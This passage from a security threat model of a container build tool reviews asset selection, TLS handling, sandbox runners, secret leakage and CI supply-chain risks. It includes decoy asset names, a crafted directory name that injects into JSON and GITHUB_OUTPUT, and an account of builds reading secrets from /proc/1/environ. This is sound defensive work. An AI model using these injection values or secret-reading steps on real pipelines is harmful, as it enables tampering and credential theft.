bumps is the answer; until then, lock changes must be a CODEOWNERS-protected path (CI-4).

**Status (2026-12-27).** Phase 1 is implemented. `internal/toolchain/toolchain.lock`
is embedded with `go:embed` and pins version, exact asset name and SHA-256 for melange,
apko and grype on darwin/linux × amd64/arm64. Verification is unconditional: an unpinned
version or platform needs `--tool-sha256`, and a digest that disagrees with the lock is
refused. The archive is hashed before anything is written, the binary goes to a temp file
in the destination directory and is renamed into place only after extraction succeeds, and
the GitHub token is never sent to the asset download (tested). `toolchain upgrade` now moves
to the locked versions rather than the latest release. Still open: cosign verification
(Phase 2), a `--toolchain-lock` override, and a `CODEOWNERS` entry for the lock file.

---

### TCH-2 — Release asset selected by substring match against a denylist

| | |
|---|---|
| **Class** | Ambiguous resource resolution — denylist-based filtering with unanchored substring matching (CWE-625 / CWE-183) |
| **STRIDE** | Tampering, Spoofing |
| **Severity** | **S4 High** (it is the delivery vehicle for TCH-1) |
| **Exploitability** | **E2 Hard** standalone |
| **Owner** | Security Engineer |
| **Lenses** | Input handling (allowlist beats denylist), Economy of Mechanism |

**Evidence.** `toolchain.go:403–416`:

```go
if strings.Contains(strings.ToLower(asset.Name), strings.ToLower(pattern)) {
 downloadURL = asset.BrowserDownloadURL
```

Selection is an **unanchored `Contains`** against patterns like `melange_linux_amd64`,
filtered only by the suffix denylist above. Three concrete failure modes:

1. **Denylist bypass by suffix.** An asset named `grype_0.111.0_linux_amd64.sha256.txt`
 is *not* skipped — its suffix is `.txt`, not `.sha256` — and *does* match the pattern.
 It would be installed as the `grype` binary. Likewise `..._linux_amd64.tar.gz.sbom.json`
 (suffix `.json`) and `..._linux_amd64.att`. This is not hypothetical upstream
 behaviour; it is the generic failure mode of denylisting filename suffixes.
2. **Prefix/suffix smuggling.** `melange_linux_amd64_PATCHED`, `evil-melange_linux_amd64`,
 and `melange_linux_amd64-v2` all match. An attacker who can add (not replace) a single
 asset to a release wins, which is a strictly weaker requirement than replacing the real
 one.
3. **Order dependence.** The loop takes the *first* match in GitHub's asset ordering, so
 which binary is installed depends on an upstream-controlled list order. Non-determinism
 in a security decision is itself the defect — and it is not only a security defect:
 *order dependence on an upstream-controlled list* violates this project's
 reproducibility constraint as well, which widens the set of reviewers who should care
 about fixing it.

**Phase 1 mitigation.** Replace the whole block with an **exact-name allowlist** derived
from the lock file: `toolchain.lock` names the exact asset filename per
`(tool, version, GOOS, GOARCH)`, and selection is `asset.Name == spec.AssetName`. No
`Contains`, no suffix denylist, no ordering dependence. Combined with TCH-1's digest check
this makes asset selection unambiguous. Unit-test with a synthetic release payload
containing all three decoy names above.

**Residual risk:** adding a new platform requires a lock entry. That is correct — an
unlocked platform should fail loudly rather than guess.

**Status (2026-12-27).** Implemented. The asset is chosen by exact name from the lock
(`<tool>_<version>_<goos>_<goarch>.tar.gz`); a release without that name is an error. A test
lists decoy assets that the old substring matcher would have picked before the real one.

---

### TCH-3 — Unbounded archive expansion and missing transport limits

| | |
|---|---|
| **Class** | Decompression bomb / uncontrolled resource consumption (CWE-409, CWE-400) |
| **STRIDE** | Denial of service |
| **Severity** | **S2 Low** |
| **Exploitability** | **E2 Hard** (requires the same position as TCH-1) |
| **Owner** | Security Engineer |
| **Lenses** | Fail Securely, Defense in Depth |

`extractFromTarGz` (`toolchain.go:461`) iterates tar entries with no cap on entry count,
so a tar with millions of headers spins the CPU before any match is found. The
`io.LimitReader(tr, maxBinaryBytes)` cap is 500 MiB per extracted file — a gzip bomb can
therefore fill 500 MiB of disk legitimately. `http.DefaultClient` is used for both the API
call (`toolchain.go:340`) and the download (`toolchain.go:430`) with **no `Timeout`**, so a
slowloris server hangs `toolchain install` indefinitely.

**Credit where due — two things are already right here**, and should not be regressed:

- The extractor matches on `filepath.Base(hdr.Name)` and writes to a fixed `destPath`
 (`toolchain.go:478`). **Zip-Slip / tar path traversal is not possible.** This is the
 correct pattern and should be preserved verbatim through any refactor.
- `setGitHubAuth` (`toolchain.go:321`) is applied to the two `api.github.com` requests and
 **not** to the asset download (`toolchain.go:425`). `GITHUB_TOKEN` is therefore not sent
 to the release CDN or to any redirect target. Correct, and worth an explicit comment so
 it is not "helpfully" added later.

**Phase 1 mitigation.** Give the toolchain a dedicated `*http.Client` with
`Timeout: 5 * time.Minute`; cap tar entries at 10 000; reduce `maxBinaryBytes` to a
realistic 250 MiB; add the regression test for the traversal case so the existing good
behaviour is locked in.

**Residual risk:** negligible. DoS against a local CLI is self-inflicted.

---

## 6. Surface 3 — TLS and custom CA handling

**STRIDE: Spoofing, Tampering, Information disclosure.**

### 6.1 The headline fact

**`tlsutil.NewTLSConfig` has zero callers.** `grep -rn "NewTLSConfig" --include='*.go' .`
returns the definition and its doc comment. Nothing else. The package doc claims it is
"Used by the toolchain manager, updater, and registry push operations"
(`tlsutil.go:64–66`). It is used by none of them.

Two independent consequences follow, and they point in opposite directions.

---

### TLS-1 — `tls.insecure` is parsed, documented, and unenforced

| | |
|---|---|
| **Class** | Security control present in the configuration surface but not wired to any enforcement point (CWE-1288); improper certificate validation (CWE-295) once it *is* wired |
| **STRIDE** | Spoofing, Tampering |
| **Severity** | **S3 Medium** today → **S5 Critical** the moment it is wired up |
| **Exploitability** | **E5 Trivial** to set; **E4** to abuse once enforced |
| **Owner** | Security Engineer |
| **Lenses** | Secure Defaults, Fail Securely, Open Design |

**Today.** `types.TLSConfig.Insecure` (`types.go:56`) is accepted by the parser and
documented as "disables TLS verification entirely". The only code that reads it is
`NewTLSConfig` (`tlsutil.go:68`), which nothing calls. A user who sets
`tls: { insecure: true }` gets **no behaviour change at all** — their builds still verify
certificates. That is accidentally safe and genuinely dangerous: the config lies to the
operator in the safe direction now, and will lie in the unsafe direction the day someone
wires the function up thinking they are fixing a bug.

**Tomorrow.** When `NewTLSConfig` is connected to the toolchain downloader — the obvious
"fix" for the custom-CA gap in TLS-2 — `InsecureSkipVerify: true` becomes reachable from a
single line of attacker-supplied YAML, and it chains directly with TCH-1: no certificate
validation plus no binary verification equals arbitrary code execution for anyone on the
network path. The `//nolint:gosec` at `tlsutil.go:69` means the linter will not object.

**Phase 1 mitigation.**

1. **Remove `Insecure` from `nimpack.yaml` entirely** — a schema removal, and therefore
 breaking by definition, but the cheapest breaking change in this document: `NewTLSConfig`
 has zero callers today, so no build's behaviour changes and no image digest changes when
 it goes; the only thing that breaks is a config that *mentions* the key. Approved
 pre-1.0 under §4.1's ruling — same declaration as CFG-1, and ADR-0002 covers CFG-1,
 TLS-1, and TLS-2 together since all three touch `types.TLSConfig`. If the debugging
 capability is genuinely needed, move it to `NIMBOPACKS_TLS_INSECURE=1` — the named
 principle in §2.1: an environment variable is a deliberate act by the person at the
 keyboard and does not travel with the repo.
2. When it is set, print a red banner on **every** affected request and refuse to combine
 it with `--push` or with `toolchain install`. Downloading an executable over an
 unverified channel is never a debugging need.
3. **Required: sequence this against CFG-4's `Decoder.KnownFields(true)`, in this exact
 order, because doing steps 3 and 4 in one PR produces the worst available user
 experience.**
  1. Keep `Insecure` in the struct.
  2. `config.Validate` hard-fails on `insecure: true` with an explicit message — "this
     field is not implemented and must not be relied upon." (Not on `insecure: false`;
     that is a no-op the user can simply delete.)
  3. CFG-4's `Decoder.KnownFields(true)` lands.
  4. Remove the field one minor release later, by which point the explicit error has
     been doing the teaching. Landing `KnownFields(true)` before the explicit hard-fail
     replaces a specific, actionable error with a generic unknown-key error for anyone who
 copy-pasted `tls: { insecure: false }` from current docs.
4. **Wire `NewTLSConfig`, after `Insecure` is removed** — not an either/or with deletion;
 TLS-2(b) explicitly needs it for the toolchain client, so "delete or wire" is resolved
 elsewhere in this document and should not be left reading as an open choice. Dead
 security code is worse than absent security code — it reads as a control during review.

**Residual risk:** an operator can still set the env var. That is the intended, visible,
non-propagating escape hatch.

**Status (2026-12-27).** The hard-fail step is implemented: `config.Validate` rejects
`tls.insecure: true` with an error that names `--ca-cert` as the alternative, and `false` or
an absent key still loads. The struct field remains so that such configs keep parsing;
removing it is the later step, after `KnownFields` becomes an error.

---

### TLS-2 — Custom CAs do not reach the toolchain downloader, and the sandbox trust store is replaced rather than extended

| | |
|---|---|
| **Class** | Incomplete propagation of a trust-anchor configuration, creating a usability cliff that pushes users toward disabling verification |
| **STRIDE** | Spoofing (via the workaround users adopt), Denial of service |
| **Severity** | **S3 Medium** |
| **Exploitability** | **E4 Easy** — this is the default experience behind any corporate proxy |
| **Owner** | Security Engineer |
| **Lenses** | Secure Defaults ("the insecure path must not be the easy path"), Economy of Mechanism |

Two halves of the same problem:

**(a) Toolchain downloads ignore `tls.ca_cert_paths`.** `internal/toolchain` uses
`http.DefaultClient` (`toolchain.go:340`, `:379`, `:430`), which knows nothing about
`TLSConfig`. A user behind a TLS-terminating corporate proxy configures
`ca_cert_paths`, watches their melange build succeed, and watches
`nimbopacks toolchain install` fail with an opaque x509 error. The documented remedy —
`tls.insecure` — does nothing (TLS-1), so the user's actual remedies are
`GODEBUG=x509ignoreCN`, hand-installing the CA system-wide, or giving up. One of those is
a security decision made in frustration.

**(b) The build sandbox's trust store is replaced, not extended.**
`MelangeEnvVars` (`tlsutil.go:98`) sets `SSL_CERT_FILE`, `CURL_CA_BUNDLE`,
`REQUESTS_CA_BUNDLE`, `GIT_SSL_CAINFO`, and `NODE_EXTRA_CA_CERTS` to a bundle containing
**only** the user's custom CAs. For OpenSSL, curl, and git, those variables *override* the
default CA file rather than adding to it. So the moment a user adds a corporate CA, every
public TLS endpoint their build touches — `proxy.golang.org`, `registry.npmjs.org`,
`repo.maven.apache.org`, PyPI — stops verifying successfully. (`NODE_EXTRA_CA_CERTS` is
the one that genuinely appends; the inconsistency makes the failure harder to diagnose.)

The predictable user response is to disable verification in their own build command, e.g.
`npm config set strict-ssl false` or `pip --trusted-host`, inside the `build.command` that
then ships into the image.

**This is the pattern to treat as a bug rather than a tradeoff: the secure path is
harder than the insecure one.**

**Required: the diagnosis is correct, but mitigation 1's original form would deepen an
existing architecture violation, so its address changes, not its content.**
`internal/utils/tlsutil.go` is already a Wolfi adapter living in the core, confirmed by:

- `ImageCACertInstallStep` (`tlsutil.go:113`) returns a `types.MelangePipelineStep` whose
 body is a shell script containing the literal melange template token
 `${{targets.destdir}}`.
- It hardcodes Alpine/Wolfi trust-store paths: `/usr/local/share/ca-certificates/` and
 `/etc/ssl/certs/`.
- A function is literally named `MelangeEnvVars` (`tlsutil.go:98`).
- Its only three consumers in the tree are `pkg/backend/wolfi/wolfi.go:95`, `:109`, `:116`.
 Nothing else calls it.

By the hexagonal lens — domain code (`internal/utils`) must not know which adapter is
loaded — a package that emits melange pipeline syntax and apk trust-store paths knows
exactly which adapter is loaded. Putting the proposed `update-ca-certificates` step (the
distribution-blessed mechanism *specifically for Alpine/Wolfi*) where the current
step-emitter lives would drive the leak deeper and make the eventual extraction more
expensive. This is recorded as a known gap in **ADR-0001** (backend-abstraction baseline,
Principal Architect).

**Phase 1 mitigation.**

1. **First, as a prerequisite — split `tlsutil` along the port/adapter line.** This is a
 near-free mechanical move today (its only callers are already in `wolfi.go`) and stops
 being free the moment a fix lands on top of the current shape, so it is sequenced ahead
 of item 2 and of CFG-1's mitigations 2 and 4 in §11's P0 ordering.
 - **Stays in `internal/utils/tlsutil.go` (backend-agnostic):** reading, resolving and
 containment-checking CA paths; PEM parsing/validation (CFG-1 mitigation 2); producing
 a verified `[]byte` bundle plus the subject/fingerprint list for logging (CFG-1
 mitigation 4); building nimbopacks' own `*http.Client` for its own egress.
 - **Moves to `pkg/backend/wolfi/` (adapter):** `MelangeEnvVars`,
 `ImageCACertInstallStep`, and every `${{ }}` token and `/etc/ssl/certs` path —
 including the `update-ca-certificates` step below. The port is "give me a verified CA
 bundle and its fingerprints"; how a bundle becomes trust inside a build sandbox is the
 backend's business.
2. Build the sandbox bundle as **system roots + custom CAs**, not custom CAs alone: copy
 the custom CAs into `/usr/local/share/ca-certificates/` and run
 `update-ca-certificates` in a pipeline step (emitted from `pkg/backend/wolfi/` per item
 1) instead of overriding `SSL_CERT_FILE`. Note for the implementer: this changes the
 melange pipeline for every user with custom CAs, so it changes their image digest — a
 reproducibility-visible change that belongs in release notes alongside CFG-1's default
 flip.
3. Give `internal/toolchain` a `*http.Client` built from `NewTLSConfig(srcDir, cfg.TLS)`
 so custom CAs apply to downloads — **after** TLS-1 removes `Insecure` from the config,
 not before. Ordering matters: wiring this up first is what turns TLS-1 from medium into
 critical.

**Residual risk:** trusting an additional CA is inherently a trust expansion. Logging the
injected subjects/fingerprints (CFG-1 mitigation 4) makes it auditable.

---

### TLS-3 — CA bundle written world-readable into the user's working tree

| | |
|---|---|
| **Class** | Insecure temporary file creation in a shared directory (CWE-377) with incorrect permissions (CWE-732) |
| **STRIDE** | Information disclosure |
| **Severity** | **S3 Medium** |
| **Exploitability** | **E3 Moderate** |
| **Owner** | Security Engineer |
| **Lenses** | Least Privilege, Secrets management (never in source) |

**Evidence.** `wolfi.go:100–105`:

```go
const bundleName = ".nimbopacks-ca-bundle.pem"
hostBundle:= filepath.Join(opts.SourceDir, bundleName)
if err:= os.WriteFile(hostBundle, pemData, 0o644); err != nil {... }
defer os.Remove(hostBundle)
```

Three problems, in order of severity:

1. **It is written into the user's git working tree**, not a temp dir. `.gitignore`
 contains no entry for `.nimbopacks-ca-bundle.pem` — verified. A concurrent
 `git add -A` during a build, or a build killed by `SIGINT`/`SIGKILL`/`os.Exit` (where
 `defer` does not run), leaves the file in the tree where the next commit picks it up.
 Chained with CFG-1, the "CA bundle" may be an SSH key, and the destination may be a
 public repository.
2. **Mode `0644`.** Every local user can read it for the duration of the build. The same
 file's sibling, `writeEnvFile` at `wolfi.go:336`, correctly uses `0600`. The
 inconsistency within one function is the tell that `0644` was not a decision.
3. The cleanup is best-effort and unordered with respect to signal handling.

**This is also a reproducibility defect, which makes the choice of destination
non-optional.** A build killed by `SIGKILL` orphans the file in the source tree; the
*next* build's `build.command` (`go build./...`, `npm pack`, a `COPY.`-shaped step) may
then see a file the previous build left behind, so the same source plus the same
`nimpack.yaml` no longer produces the same image digest — a direct violation of the
project's reproducibility constraint, the same TB-6 pattern noted in §2.

**Phase 1 mitigation, required to target the per-build work dir specifically, not
`cache.CacheDir`'s shared root.** Write the bundle into the directory returned by
`cache.NewBuildWorkDir` with mode `0600` — **not** `SourceDir`, and not the shared
`CacheDir` root either. Relocating it to `CacheDir`'s root would trade a loud failure
mode (a stray file visible in `git status`) for a quiet one (an orphaned file persisting
indefinitely in TB-6's shared, cross-project cache). `NewBuildWorkDir` already allocates
a fresh timestamped directory per build, which is the correct scope. Confirm
`nimbopacks cache clean` removes it. melange already receives `--source-dir` separately,
so the bundle can be mounted or referenced from the work dir. If it must land in the
source tree for the sandbox to see it, use `0600` **and** add
`.nimbopacks-ca-bundle.pem` to `.gitignore` **and** register a signal handler that removes
it. Regression test: assert the file mode is `0600` and that the path is under the
per-build work dir, never under `SourceDir` or directly under `CacheDir`.

**Residual risk:** a hard `SIGKILL` can still orphan the file inside its per-build
directory. `nimbopacks cache clean` is the backstop there; the `.gitignore` entry remains
the backstop for the commit path if the source-tree fallback is ever used.

---

## 7. Surface 4 — Container runner privileges

**STRIDE: Elevation of privilege, Tampering.**

### RUN-1 — Silent downgrade from the bubblewrap sandbox to the Docker runner

| | |
|---|---|
| **Class** | Silent security-control downgrade — automatic substitution of an unprivileged sandbox with a root-equivalent one, with no operator consent (CWE-636: not failing securely) |
| **STRIDE** | Elevation of privilege |
| **Severity** | **S4 High** |
| **Exploitability** | **E4 Easy** — bubblewrap is absent by default on WSL2, macOS, and most rootless container environments |
| **Owner** | Principal Architect (backend behaviour), Security Engineer (sign-off) |
| **Lenses** | Fail Securely, Least Privilege, Secure Defaults |

**Evidence.** `detectMelangeRunner` (`wolfi.go:294`):

```go
if _, err:= exec.LookPath("bwrap"); err == nil { return "" } // bubblewrap
if _, err:= exec.LookPath("docker"); err == nil { return "docker" }
return ""
```

and `wolfi.go:89–92` appends `--runner docker` and prints
`→ Runner: docker (bubblewrap not available)`.

The two runners are not interchangeable security boundaries:

| | bubblewrap | docker |
|---|---|---|
| Privilege required | Unprivileged user namespace | Docker daemon, running as **root** on the host |
| Boundary | seccomp + userns, no host daemon | A root daemon the client can instruct |
| Failure mode of a sandbox escape | Escapes to the invoking user | Escapes to root |

The code picks the second one automatically, based on nothing but which binary happens to
be installed, and announces it as an informational line among dozens of build-log lines.
The thing being executed inside that boundary is `build.command` from `nimpack.yaml` —
i.e. §4.0's "this config is a shell script". **The isolation strength of the only barrier
between untrusted config and the host is chosen by `exec.LookPath`.**

**Honest limitation.** I have **not** demonstrated a host escape. Docker is not installed
in this environment, so melange's docker runner could not be exercised, and the precise
container configuration melange requests (privileged? socket mounted? user namespace
remapping?) is determined inside melange, not here, and I have not audited melange's
source. I am therefore **not** claiming "docker runner equals container escape".

**What I am claiming, and what I can demonstrate from this repository alone**, is the
control-downgrade defect: a security boundary is swapped for a materially different one
automatically, silently, and without the operator being asked. That is a finding on its
own terms regardless of how melange configures the container, and it is the part this
project owns and can fix. The incremental question — how much privilege the docker runner
actually grants — is a follow-up that needs Docker.

**Phase 1 mitigation.**

1. **Do not auto-select the docker runner.** When `bwrap` is absent, fail with an
 actionable error: *"bubblewrap not found. Install it (`apt install bubblewrap`), or
 re-run with `--runner docker` to build inside a Docker container managed by the host's
 root daemon — this is a weaker isolation boundary and your `build.command` will run
 with the daemon's privileges."*
2. Add `--runner` to the CLI and `build.runner` to nothing — keep it a **flag only**, not
 a `nimpack.yaml` field. A repository must not be able to choose its own sandbox
 strength; that is the operator's call, and making it a config field would re-create
 CFG-1's shape. This is the fourth instance of §2.1's named principle.
3. **Required addition: `--runner` is a Wolfi concept and must not harden into a
 backend-agnostic CLI contract.** bubblewrap and docker are *melange* runners. The CLI
 surface is a public contract, so a bare `--runner` flag silently promotes a Wolfi
 implementation detail into it — a second backend would either have to pretend to
 understand `--runner`, or the core would have to `switch` on backend name to decide
 whether the flag is legal, which is the "no switch on language/backend in the core"
 invariant breaking by another name. Pre-1.0 and with one backend, this does not need
 `--backend-opt runner=docker` ceremony; it needs one cheap constraint: **the set of
 valid `--runner` values is supplied by the selected backend, not hardcoded in `cmd/`.**
 `cmd/` passes the string through; the backend validates it and errors on an unknown
 value. ADR-0001 (Principal Architect) records `--runner` as a known Wolfi leak in the
 CLI surface.
4. Print the selected runner in the build summary unconditionally. **Gate the SBOM
 build-metadata half on a verified no-digest-change test before adding it** — if the
 runner name reaches anything that affects the image digest, the same source plus the
 same `nimpack.yaml` produces different output on a bwrap machine versus a docker
 machine, which breaks the reproducibility constraint directly. Worth confirming before
 shipping rather than discovering after someone's reproducibility check fails.
5. Regression test: with a stubbed `exec.LookPath` reporting no `bwrap` and a present
 `docker`, `BuildPackage` must return an error and must not append `--runner docker`.

**Residual risk:** an operator who passes `--runner docker` accepts the weaker boundary
knowingly. Documented in `docs/security/`, and re-evaluated once melange's docker-runner
configuration can be audited with Docker available.

**Sequencing note:** CFG-3's own severity line reads "S4 if the runner is docker" — RUN-1
is a severity multiplier for CFG-3. Both are P1; land RUN-1 first so CFG-3 is scored
against the runner state that is actually in effect, not split across tranches in the
wrong order (§11).

**Status (2026-12-27).** Implemented. There is no automatic fallback: without
`bwrap` the wolfi backend fails with an error that names `--runner docker`. `--runner` is a
CLI flag on `build` and `update` only (never a `nimpack.yaml` field), the wolfi backend owns
the valid set (`bubblewrap`, `docker`), and every build prints the runner it uses. A test
stubs `LookPath` with only `docker` present and asserts the build refuses before creating a
work directory.

---

### RUN-2 — CI disables kernel unprivileged-userns hardening to make the sandbox work

| | |
|---|---|
| **Class** | Host hardening control disabled to accommodate a build sandbox |
| **STRIDE** | Elevation of privilege |
| **Severity** | **S2 Low** on GitHub-hosted runners / **S5 Critical** if ever copied to a self-hosted runner |
| **Exploitability** | **E5 Trivial** to reach the code path (any PR touching the matched paths) |
| **Owner** | Security Engineer |
| **Lenses** | Defense in Depth, Minimize Attack Surface |

`.github/workflows/samples.yml:66–70`:

```yaml
- name: Enable rootless melange (bubblewrap)
 run: |
 sudo apt-get update
 sudo apt-get install -y bubblewrap
 sudo sysctl -w kernel.apparmor_restrict_unprivileged_userns=0
```

The job then builds every affected sample, executing `build.command` from
`samples/**/nimpack.yaml` — files a fork PR can modify. The workflow trigger is
`pull_request` (not `pull_request_target`), so a fork PR gets a read-only `GITHUB_TOKEN`
and no secrets, and the runner is an ephemeral single-use VM. That containment is what
holds the severity to low **today**, and it is contingent on facts that are not written
down anywhere.

The durable risk is propagation: this is the snippet an enterprise adopter will copy into
their own pipeline, where the runner is long-lived, self-hosted, and shares a host with
other jobs. There it is a direct path from a PR to the kernel's unprivileged-userns attack
surface on a persistent machine.

**Phase 1 mitigation.** Keep the sysctl — it is necessary and acceptable on an ephemeral
GitHub-hosted runner — but make the reasoning explicit and non-copyable:

1. Add a comment block above it stating that it is safe **only** because the runner is
 ephemeral, single-tenant, and the trigger is `pull_request` with a read-only token, and
 that it **must not** be used on a self-hosted runner.
2. Add `if: runner.environment == 'github-hosted'` so the step cannot silently run on a
 self-hosted runner that someone later adds to the pool.
3. Document the self-hosted guidance in `docs/security/` before the first enterprise
 adopter asks.

**Residual risk:** accepted and recorded. Revisit if self-hosted runners are ever
introduced — that change requires security sign-off.

---

### RUN-3 — The published release image ships a shell

| | |
|---|---|
| **Class** | Deviation from the project's own minimal-runtime baseline (NIST SP 800-190 §4.5) |
| **STRIDE** | Elevation of privilege (post-compromise), Tampering |
| **Severity** | **S2 Low** |
| **Exploitability** | **E1 Theoretical** (requires prior code execution in the container) |
| **Owner** | CTO (product decision), Security Engineer (advice) |
| **Lenses** | Container hardening, Minimize Attack Surface |

`apko.yaml` ships `bash~5.3-r12` alongside `melange`, `apko`, and `grype`. The image
otherwise meets the baseline well: `run-as: 65532`, a `nonroot` user and group, explicit
entrypoint, `layering: {strategy: origin, budget: 10}`, no package manager.

The shell is **defensible** — `nimbopacks` executes melange, which executes build pipeline
`runs:` scripts, which need `/bin/sh`. This is a build tool, not an application runtime.
But it should be a recorded decision rather than an unexamined dependency, because
"minimal, no shell" is a claim the project makes about the images it *produces* and a
reader will reasonably apply it to the image it *ships*.

**Phase 1 mitigation.** Record it as a short ADR (Principal Architect has taken this one —
it is an architecture decision with a rejected alternative, a shell-free tool image, which
is exactly the ADR shape) stating that the Nimbopacks tool image intentionally contains
`bash` because melange pipelines require a shell, that this does not apply to images
Nimbopacks builds, and that application images produced by the packs must remain
shell-free by default with a `-dev` variant as the opt-in.

**Residual risk:** accepted. Re-examine if a shell-free melange execution mode appears.

---

### RUN-4 — A build can read every secret in nimbopacks' environment (fixed)

| | |
|---|---|
| **Class** | Exposure of sensitive information through the process environment (CWE-526, CWE-214) |
| **STRIDE** | Information disclosure |
| **Severity** | **S5 Critical** in CI (registry, cloud and repository credentials) |
| **Exploitability** | **E5 Trivial** — one line in a build command, or in any script a dependency runs |
| **Owner** | Principal Architect (`internal/toolenv`), Security Engineer (sign-off) |

**Evidence.** melange, apko and grype were started with the whole environment. melange clears the build
step's own variables, but bubblewrap is process 1 inside the sandbox and keeps the originals. Measured on
2027-01-01 with melange v0.64.1: a build command read two canary variables from `/proc/1/environ` and wrote
them into the image. A build also has network access, so it could have sent them anywhere.

**Mitigation.** `internal/toolenv` gives melange, apko and grype an allowlist without credentials. None
of them gets the registry credentials: nimbopacks pushes the image itself (ADR-0008).
Unit tests check what each tool receives, using scripts in place of the tools. `check-env.sh` repeats the
attack on a build in CI with the real melange.

**Residual.** S3/E4: a password inside a proxy URL is still readable, because builds need the proxy. Use a
proxy that needs no password for untrusted builds. `build --push` holds the
registry credentials on the machine that ran the build; `nimbopacks push` from a separate job keeps them
off it. Registry credential helpers inherit the environment of nimbopacks, without its source token. `--runner docker` was not tested. `HTTP_AUTH`, which melange and apko read for private APK
repositories, is no longer passed, because the build could read it; such repositories need another way in.

---

## 8. Surface 5 — GitHub Actions supply chain

**STRIDE: Tampering, Elevation of privilege, Spoofing, Repudiation.**

**What is already correct**, and must not regress: `permissions: contents: read` as the
default in every workflow; per-job elevation only where needed; `concurrency` groups;
`persist-credentials: false` in `scorecard.yml`; `BASE_REF` passed through `env:` rather
than interpolated into the shell in `commit-lint.yml` (the textbook expression-injection
defence, done right); Dependabot covering both `github-actions` and `gomod`; **no
`pull_request_target` anywhere**; and most third-party actions already SHA-pinned.

---

### CI-1 — Unpinned Wolfi package resolution inside the privileged signing step

| | |
|---|---|
| **Class** | Unpinned dependency resolution inside a step holding release-signing authority (TOCTOU on an upstream package channel) |
| **STRIDE** | Tampering, Spoofing |
| **Severity** | **S5 Critical** — it reaches a published, cosign-signed, Rekor-logged release |
| **Exploitability** | **E2 Hard** — requires compromising a Wolfi package |
| **Owner** | Security Engineer (with CTO for the SLSA roadmap) |
| **Lenses** | Supply chain (pin dependencies with committed lockfiles), Least Privilege |

`.github/workflows/release.yml:84–117`. The `oci-image` job holds `packages: write` and
`id-token: write` — i.e. the authority to push to GHCR *and* to obtain the OIDC token that
cosign uses for keyless signing. Inside it:

```yaml
- uses: wolfi-dev/wolfi-act@d78f3659c50c4520e222df428f4903a1c4b0c6ee # main
 with:
 packages: apko,cosign,crane
```

The *action* is SHA-pinned. The **packages it installs are not**: `apko,cosign,crane`
resolve to whatever Wolfi publishes at the moment the release runs. A compromised Wolfi
`cosign` or `apko` package executing at that moment has, in a single step: the GHCR push
token, the OIDC identity, and the content of the image about to be signed. It could
publish an arbitrary image under `ghcr.io/nimbostack/nimbopacks`, sign it with the
project's genuine identity, and have Rekor attest to it. Every downstream
`cosign verify` would pass.

This is the **highest-blast-radius finding in the model**: it is the one place where a
compromise produces a correctly-signed malicious release. Exploitability is low — Wolfi is
well defended — but the project targets SLSA Build L3, and L3 does not permit an
unpinned dependency inside the build-and-sign step.

**Secondary issues in the same workflow:**

- `goreleaser-action` with `version: latest` (`release.yml:34`) — the action is pinned, the
 GoReleaser binary it downloads is not.
- `chainguard-dev/actions/setup-melange@de68b87… # main` and `wolfi-act@d78f365… # main`
 are SHA-pinned to commits on a **moving branch**, so Dependabot bumps track `main`
 rather than tagged releases. The pin is sound; the review cadence is the gap.

**Phase 1 mitigation.**

1. Pin the Wolfi packages by exact version:
 `packages: apko=1.2.2-r1,cosign=<ver>,crane=<ver>` — the same discipline `apko.yaml`
 already applies with `melange~0.48.2-r1`. The project pins its own runtime packages but
 not its signing-step packages; close the inconsistency.
2. Pin `goreleaser-action`'s `version:` to an exact GoReleaser release.
3. Split the step: build/push with the GHCR token, then sign in a **separate step** that
 holds `id-token: write` but not the push token. Least Privilege — no single step should
 hold both "can publish" and "can sign".
4. Add a release-verification job that `cosign verify`s the published digest and checks
 the Rekor entry before the release is marked complete.

**Residual risk:** pinned versions must be bumped, and a bump is a trust decision. Route
`release.yml` and `apko.yaml` through CODEOWNERS (CI-4) so every bump gets security
sign-off.

---

### CI-2 — Release tags are not protected, so the signing workflow is not gated by merge authority

| | |
|---|---|
| **Class** | Missing authorisation gate on a privileged trigger (CWE-862) |
| **STRIDE** | Elevation of privilege, Spoofing, Repudiation |
| **Severity** | **S5 Critical** |
| **Exploitability** | **E3 Moderate** — requires repository write access, or a compromised workflow holding `contents: write` |
| **Owner** | CTO, escalating to the repository owner (@NeoMotsumi); branch and tag protection need admin rights |
| **Lenses** | Least Privilege, CI/CD supply chain, Complete Mediation |

`release.yml:3–6` triggers on `push: tags: ['v*.*.*']`. Branch protection on `main` does
**not** protect tags — they are a separate GitHub ruleset. Merging to `main` and creating
release tags are reserved to the repository owner, but today that is policy text, not an
enforced control.

Consequences: anyone with write access can push `v9.9.9` and trigger a signed GHCR release
from **arbitrary tree content**, bypassing every review gate on `main`. The `goreleaser`
job holds `contents: write`; a compromise there could create the tag that triggers the
`oci-image` job. And because the tag is the only record of what was released, a
force-pushed tag breaks attribution — the Repudiation leg of STRIDE.

**Phase 1 mitigation.**

1. **Tag protection ruleset on `v*`** — restrict tag creation and deletion to the
 repository owner, and block tag updates. Requires repository admin rights; it cannot be
 set from a pull request.
2. Add a guard step at the top of `release.yml` that fails unless the tag's commit is an
 ancestor of `origin/main`. That is enforceable from this repository and catches
 releases cut from unreviewed trees.
3. Branch protection on `main`: required CODEOWNERS review, required status checks
 (CI + CodeQL + Scorecard), signed commits, linear history, no force pushes. Also
 requires admin rights.

**Residual risk:** the owning account remains the trust root. Enforce 2FA/hardware
keys and require signed tags.

---

### CI-3 — `GITHUB_OUTPUT` / matrix injection via an attacker-controlled path component

| | |
|---|---|
| **Class** | Output injection into `$GITHUB_OUTPUT` from unsanitised filesystem input, feeding `fromJSON` (CWE-74 variant specific to Actions) |
| **STRIDE** | Tampering |
| **Severity** | **S3 Medium** |
| **Exploitability** | **E4 Easy** — one directory added in a fork PR |
| **Owner** | Security Engineer |
| **Lenses** | Input handling (validate on format, reject ambiguous input), Agentic/tool-use (never let controlled strings reach an interpreter unsanitised) |

**Attack path.** `samples.yml:42–48` runs `./samples/affected-samples.sh` on the PR head
and writes its output with `echo "matrix=$matrix" >> "$GITHUB_OUTPUT"`. The script
(`samples/affected-samples.sh:31–35`) discovers sample names from disk:

```bash
mapfile -t ALL_SAMPLES < <(find "$repo_root/samples" -mindepth 3 -maxdepth 3 -name nimpack.yaml | sed...)
```

and serialises them with `to_json_array` (`:49`), whose own comment states the assumption
that makes it a vulnerability:

```bash
# to_json_array <item...> — no jq dependency; sample names are always
# plain "lang/name" tokens, so no escaping is needed.
```

The names come from a PR-controlled directory tree, so the assumption does not hold. A PR
that adds `samples/go/foo"},{"x":"y/nimpack.yaml` breaks out of the JSON string. A PR that
adds a directory containing a **newline** — which git permits — injects a second line into
`$GITHUB_OUTPUT`, letting the attacker define arbitrary step outputs for the `changes`
